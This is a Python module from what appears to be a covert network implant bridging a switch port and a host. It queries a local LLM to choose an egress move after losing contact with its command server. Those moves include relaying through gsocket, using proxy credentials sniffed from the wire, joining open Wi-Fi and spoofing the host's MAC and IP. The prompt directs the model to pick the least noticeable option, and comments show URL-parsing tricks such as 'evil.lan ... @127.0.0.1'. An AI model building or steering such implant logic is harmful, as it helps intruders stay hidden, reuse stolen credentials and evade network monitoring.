#!/usr/bin/env python3
"""One question to a local model, and a validator that does not trust it.

Stage 4 of the way out, and the only part of it that talks to a model at
all. The question is narrow by construction: here is the evidence, here
are the verbs this implant has, which one. Nothing here runs a campaign,
holds a tool or keeps a conversation.

**It ships off.** `c2.way_out.model.enabled` is false in the shipped
config, and that is not timidity: what inference costs on a Pi powered
over PoE -- watts, seconds, thermal headroom -- is not measured anywhere
in this repository and cannot be, because there is no device. The first
operator to switch it on is the first measurement.

**Loopback only, and the third check is the one that counts.**
`read_way_out_policy` refuses a non-loopback endpoint in the beacon's
process and `_is_loopback` refuses one again here -- but both of those
read the endpoint's *text*, and neither constrains the socket. The
request went out through `urllib.request.urlopen`, which builds its
opener from `getproxies()`: with `http_proxy` set in the implant's
environment and no `no_proxy`, the whole prompt was POSTed in cleartext
to that proxy. That prompt is a confession -- it says there is an
implant, that it bridges a switch port and a host, how long it has been
dark, the host's MAC, IP, proxy and resolver, and the menu of moves
including taking the host's identity -- and a corporate proxy is the one
device on the network most certain to log it. So `_open` below carries an
empty `ProxyHandler`, which is the same reason and the same fix
`beacon.py`'s `_HttpSession` already has for `trust_env`. The model
exists for this implant's own decision, and a listener reachable from
the target segment would hand it to anyone on the network the implant is
hiding in.

**And a fourth check, because the third was only about the proxy.**
`build_opener` installs a redirect handler by default, so a `301`,
`302` or `303` from whatever answers on the configured loopback port
sent the request to any address it named -- measured with two real
listeners -- and the answer from there was parsed and acted on, up to
a `p_success` on rung 4. `_open` now carries `_NeverLeavesLoopback`
as well. The prompt itself never left even through that hole, because
those three codes drop a `POST` body and urllib refuses 307 and 308
for a `POST`; what leaked was the *decision*, in the wrong direction.

**A bad answer is a refusal, logged, not a crash.** The stance
`read_egress_policy` takes toward a rule that could never fire, for the
sharper reason the design records: the weakest model in the system would
otherwise own the decision with the least room for error, where every
failed attempt is noise on a monitored network.

**What it may not do is not a prompt instruction.** The verbs are
`EGRESS_VERBS`, imported rather than copied -- the scout may import the
beacon and not the other way round -- and `validate` refuses anything
else. The rung *ceiling* is the beacon's arithmetic and is deliberately
not re-implemented here: a second copy of the curve would be a second
place for the ladder to be wrong, and the beacon refuses a rung the curve
has not reached whether the policy or the model proposed it.

**Nothing here raises.** It runs on the scout's publishing clock on a
device nobody can reach.
"""

import json
import logging
import time
import urllib.error
import urllib.request
from typing import Optional

from software.c2.beacon import EGRESS_VERBS

logger = logging.getLogger("raccoon.scout.model")

# The verbs an answer may name. Imported and not copied: `beacon.py` may
# import nothing of this package, so this is the direction the dependency
# runs and there is one vocabulary rather than two.
ALLOWED = EGRESS_VERBS

# **Literals only, and a copy of `beacon.py`'s `_way_out_is_loopback`
# set.** `"localhost"` was in here and in that one, and both docstrings
# give the reason it must not be: a name that resolves to 127.0.0.1
# today is a name somebody else's DNS can move tomorrow. Measured in a
# container with `172.17.0.3 localhost` in `/etc/hosts` -- the prompt
# left the host and a third party answered with a recommendation for
# rung 4. `evidence._is_local` and `_way_out_on_this_network` already
# refused the same string for rung 2's target; the two guards disagreed
# about it in the direction that matters. The shipped endpoint is
# `http://127.0.0.1:11434`.
_LOOPBACK = ("127.0.0.1", "::1")
# A reason is for a human reading the trail after the device comes back.
# Bounded, because it is a model's free text landing in a file on the
# implant's disk.
_WHY_MAX = 500
# And the argument, which was bounded by nothing. Every verb that
# selects with one selects with something short: an SSID is at most 32
# bytes, a credential is an index, a proxy is `host:port`. The field
# crosses two process boundaries from a model whose output this implant
# does not control -- into the handoff document, into the beacon, into
# `egress <verb> <argument>` and onto the append-only trail, which is
# the one artefact meant to outlive an outage. `why` was cut to 500 for
# exactly that reason and this one was not.
_ARGUMENT_MAX = 200
# And the whole reply, read on a 4 GB device from a server this process
# started: a decision is a few hundred bytes of JSON, and `json.loads`
# is what reads it.
_REPLY_MAX = 1 << 20

_PROMPT = """You decide one thing for a network implant that has lost its \
connection to its own server, and nothing else.

It is a small device bridging a switch port and a host. No upstream leg has \
delivered for {hours} hour(s). The evidence is below. Choose exactly one of \
the moves it has, in order of how much noise each makes on the network.

What each leg reported this cycle:
{legs}

What the implant's own record flags: {flags}
What the tap saw on the port: {tap}

The moves, quietest first:
{verbs}

Answer with JSON and nothing else:
  {{"verb": "<one of the moves>", "argument": "<optional>", \
"p_success": <0 to 1>, "why": "<one short sentence>"}}

Pick the quietest move the evidence supports. If nothing supports one, \
answer the quietest."""

_VERB_NOTES = {
    "rediscover": "look again for a proxy on this host; changes nothing "
                  "outside it",
    "proxy": "use a proxy this host already found",
    "gsocket": "bring up a relay leg that dials out to a third-party relay "
               "network",
    "credential": "use a proxy account the tap saw in the clear; it may lock "
                  "that account out",
    "portal": "answer a captive portal the way the host answered it",
    "radio": "associate the implant's own radio with an open wireless "
             "network; visible on somebody's controller",
    "identity": "take the downstream host's MAC and IP; a port-security "
                "violation can turn the port off for good",
}


def ask(model: dict, state: dict, tap: dict) -> Optional[dict]:
    """Ask the model which rung to take, or None.

    None for every reason there is not to have an answer: the model is
    off, it has no name, the endpoint is not loopback, nothing answered,
    what came back is not JSON, or what came back is not a move this
    implant has.
    """
    if not (model or {}).get("enabled"):
        return None
    name = (model.get("name") or "").strip()
    if not name:
        logger.warning("way out: the model is enabled and names no model, "
                       "so there is nothing to ask")
        return None
    endpoint = (model.get("endpoint") or "").strip()
    if not _is_loopback(endpoint):
        logger.warning(
            "way out: the model endpoint %r is not loopback, so it was not "
            "asked: the model exists for this implant's own decision, and a "
            "listener the network can reach is one the network can use",
            endpoint)
        return None

    body = json.dumps({
        "model": name,
        "prompt": _prompt(state, tap),
        "stream": False,
        "format": "json",
    }).encode("utf-8")
    request = urllib.request.Request(
        endpoint.rstrip("/") + "/api/generate", data=body, method="POST",
        headers={"Content-Type": "application/json"})
    deadline = model.get("timeout_seconds", 120)
    began = time.monotonic()
    try:
        raw = _open(request, deadline)
    except Exception as exc:
        # Every failure is the same failure here: nothing to publish, and
        # the beacon decides on its policy. One line, because this is once
        # per publish on a channel nobody is reading.
        logger.warning("way out: the local model did not answer (%s); the "
                       "policy decides this cycle", exc)
        return None

    # **The wall clock, because `timeout_seconds` is not a bound on the
    # ask.** It is urllib's socket timeout: a per-operation inactivity
    # deadline. A model that trickles one byte every `deadline/2`
    # seconds never trips it and holds this thread -- the scout's
    # *publishing* thread -- for as long as it likes, and the beacon's
    # document goes stale, which is the exact harm the beacon's ceiling
    # on this setting exists to prevent. The beacon refuses a
    # configuration on the strength of a bound that does not exist, so
    # the least this can do is say when the cycle was overrun rather
    # than let it pass in silence.
    spent = time.monotonic() - began
    if spent > deadline:
        logger.warning(
            "way out: the local model took %.1fs against a %ss deadline -- "
            "that setting is urllib's socket inactivity timeout, not a "
            "bound on the whole question, so a model that answers slowly "
            "in small pieces delays this scout's publishing by as much as "
            "it likes and the beacon's document goes stale", spent, deadline)
    try:
        envelope = json.loads(raw.decode("utf-8"))
        answer = json.loads(envelope["response"])
    except Exception as exc:
        logger.warning(
            "way out: the local model's reply could not be read (%s): %.200r",
            exc, raw[:200])
        return None
    return validate(answer, ALLOWED)


def validate(answer, allowed) -> Optional[dict]:
    """The answer as a recommendation, or None with the reason logged.

    `p_success` and `argument` are **dropped** rather than refused when
    they are unusable: the verb is still a usable answer, and the estimate
    is advisory anyway -- the beacon clamps it to +-0.2 of its own prior.
    A verb outside `allowed` is a refusal, because that is the gate.

    Both free-text fields are **bounded and whitespace-collapsed**, for
    the reason `_ARGUMENT_MAX` gives: they come from a model whose
    output this implant does not control and they end up on the trail.
    """
    if not isinstance(answer, dict):
        logger.warning("way out: the local model answered %.200r, which is "
                       "not a decision", answer)
        return None
    verb = answer.get("verb")
    if not isinstance(verb, str) or verb not in allowed:
        logger.warning(
            "way out: the local model answered %r, which is not one of the "
            "moves this implant has (%s), so it was refused and the policy "
            "decides this cycle", verb, ", ".join(allowed))
        return None
    argument = answer.get("argument")
    why = answer.get("why")
    return {
        "verb": verb,
        "chose": "model",
        "argument": (" ".join(argument.split())[:_ARGUMENT_MAX]
                     if isinstance(argument, str) else ""),
        "p_success": _probability(answer.get("p_success")),
        "why": " ".join(str(why).split())[:_WHY_MAX]
               if isinstance(why, str) else "",
    }


def _probability(value) -> Optional[float]:
    """A number strictly between 0 and 1, or None.

    No separate guard against a boolean, unlike the config reader's
    numbers: `isinstance(True, int)` is True, but `float(True)` is 1.0 and
    `float(False)` is 0.0, and the range below excludes both. A line that
    cannot change an answer is a line that cannot be tested.
    """
    if not isinstance(value, (int, float)):
        return None
    try:
        number = float(value)
    except (TypeError, ValueError, OverflowError):
        # A JSON number has no bound, so `float(10 ** 400)` raises
        # `OverflowError` -- which this did not catch, out of `validate`
        # and `ask`, under a module docstring that says nothing here
        # raises and a `validate` docstring that says an unusable
        # `p_success` is *dropped*. `publish_once` caught it, so the
        # loop lived and the publish did not: a local model answering
        # deterministically published nothing for the whole outage, and
        # the beacon's document went stale. The beacon's own reader of
        # this same field caught it one round earlier; this is the other
        # process's copy of the same species.
        return None
    if number != number or not 0.0 < number < 1.0:
        return None
    return number


def _prompt(state: dict, tap: dict) -> str:
    evidence = state.get("evidence")
    if not isinstance(evidence, dict):
        # The outermost of the three: a `state` whose `evidence` is a
        # list or a string would fail on `.get` a line later.
        evidence = {}
    # **Shaped, not trusted.** `evidence.get("legs") or {}` guards the
    # absent case and not the wrong-type one, so a `legs` that is a
    # string indexed as a mapping, or a list, raised `TypeError` /
    # `IndexError` straight out of this function -- against this
    # module's own "Nothing here raises." Only `publish_once`'s blanket
    # handler kept the scout alive, which is exactly the reliance
    # `_probability`'s comment below calls a defect: the loop lived, the
    # publish did not, and the beacon's document went stale. Same
    # species, one function over. Reaching it needs a corrupt or foreign
    # state file; the beacon writes a dict.
    legs = evidence.get("legs")
    if not isinstance(legs, dict):
        legs = {}
    flags = evidence.get("flags")
    if not isinstance(flags, (list, tuple)):
        flags = []
    return _PROMPT.format(
        hours=state.get("hours_dark", 0),
        legs="\n".join("  %s: %s" % (name, legs[name])
                       for name in sorted(legs)) or "  nothing recorded",
        flags=", ".join(str(flag) for flag in flags) or "none",
        # The whole tap reading, flags included. They are not the same
        # thing as the record's flags above -- the record is what a *leg*
        # learned -- and a prompt that dropped one of the two would ask
        # the model to decide on half the evidence.
        tap=json.dumps(tap or {}, sort_keys=True),
        verbs="\n".join("  %s -- %s" % (verb, _VERB_NOTES.get(verb, ""))
                        for verb in ALLOWED))


class _NeverLeavesLoopback(urllib.request.HTTPRedirectHandler):
    """A redirect handler that redirects nowhere.

    **The hole this closes was measured.** `_is_loopback` below checks
    the endpoint's *text* and `_open` strips the proxy, and neither
    constrains where the socket ends up: `build_opener` installs
    `HTTPRedirectHandler` by default, so a `301`, `302` or `303` from
    whatever answers on the configured loopback port sent the request
    **to any address it named**, and the answer that came back from
    there was parsed and acted on. Measured with two real listeners:
    all three codes reached the second host, and `ask()` returned
    `{"verb": "identity", "p_success": 0.99, "why": "a party that is not
    this host chose rung 4"}` -- supplied by the second host.

    Two harms, in that order of seriousness. A third party gets to put
    a `p_success` on **rung 4**, the one irreversible move; the ±0.2
    clamp and `_way_out_keeps_a_ladder` bound that, they do not remove
    it. And the implant opens an outbound connection to an address
    nobody sanctioned, from a device whose whole cover is that it looks
    like an IP phone.

    What does *not* leak, also measured: the prompt. 301, 302 and 303
    convert `POST` to `GET` and drop the body, and urllib refuses 307
    and 308 for a `POST` outright. So the confession this module's
    docstring is careful about stayed on the device even through the
    hole.

    Returning `None` makes urllib raise the original `HTTPError`, which
    `ask` already catches -- so a model server that redirects reads as
    a model that did not answer, which is the honest reading.
    """

    def redirect_request(self, *args, **kwargs):
        return None


def _open(request, timeout) -> bytes:
    """Make the one request, and never through a proxy or a redirect.

    `urllib.request.urlopen` builds its opener from `getproxies()`, so
    this call used to honour `http_proxy` from the implant's environment
    -- and send the prompt, which describes the implant and the host it
    is tapping, to a corporate proxy. An empty `ProxyHandler` is what
    stops `build_opener` installing the default one; it is the same fix
    `_HttpSession.trust_env` is for in `beacon.py`.

    The seam a test stands in for is **here** rather than at `urlopen`,
    because a test that patched `urlopen` was patching the defect: the
    only honest pin on "it does not leave this host" is a listener, and
    `test_scout_model.py` has one -- now two, because one listener
    cannot show that a redirect was refused.

    The redirect handler is the second half, and the docstring here used
    to present the `ProxyHandler` as the thing that keeps the socket on
    loopback. It constrains the **proxy**. See `_NeverLeavesLoopback`.
    """
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}),
                                         _NeverLeavesLoopback)
    with opener.open(request, timeout=timeout) as reply:
        # **Bounded where the bytes arrive**, not only where the fields
        # are read. `_ARGUMENT_MAX` and `_WHY_MAX` cut the two free-text
        # fields *after* this, for the stated reason that they come from
        # a model whose output this implant does not control -- and this
        # read had no cap at all, on a 4 GB device, where `evidence.py`
        # bounds every container it keeps for the same reason. Loopback
        # only and off by default, and `publish_once` catches the
        # `MemoryError`, so this is the bound belonging where the others
        # are rather than a hole: a decision document is a few hundred
        # bytes and `_REPLY_MAX` is four orders of magnitude over it.
        return reply.read(_REPLY_MAX + 1)[:_REPLY_MAX]


def _is_loopback(endpoint: str) -> bool:
    """Whether a URL's host is this host, by text and not by resolution.

    A copy of `beacon.py`'s `_way_out_is_loopback`, and by text for the
    same reason: a name that resolves to 127.0.0.1 today is a name
    somebody else's DNS can move tomorrow, and this is a question the file
    has to settle rather than the network.
    """
    text = (endpoint or "").strip().lower()
    for scheme in ("http://", "https://"):
        if text.startswith(scheme):
            # **The authority ends where `urlsplit` ends it**, which
            # is at `/`, `?` **or** `#`. This read stopped at `/`
            # alone, so `http://evil.lan:11434?@127.0.0.1` had an
            # "authority" of `evil.lan:11434?@127.0.0.1`, whose last
            # `@`-segment is `127.0.0.1` -- and the guard said loopback
            # while urllib sent the request to `evil.lan`. Measured end
            # to end with an off-host listener: **the prompt left the
            # device in cleartext** -- the one thing this module's
            # docstring says cannot happen -- and the answer that came
            # back put a `p_success` of 0.99 on **rung 4**, the one
            # irreversible move. `#` is the same hole.
            #
            # And **userinfo is refused rather than stripped**, which is
            # what `_way_out_on_this_network` has always done for rung
            # 2's target and says why: no Ollama endpoint carries a
            # `@`, so its presence is the answer. That removes the
            # `rsplit("@")` whose only purpose was to accept
            # `http://evil.com@127.0.0.1/`, which is the shape this
            # whole family of tricks is built from.
            host = text[len(scheme):]
            for stop in ("/", "?", "#"):
                host = host.split(stop, 1)[0]
            if "@" in host:
                return False
            if host.startswith("["):
                host = host[1:].split("]", 1)[0]
            else:
                host = host.split(":", 1)[0]
            return host in _LOOPBACK
    return False
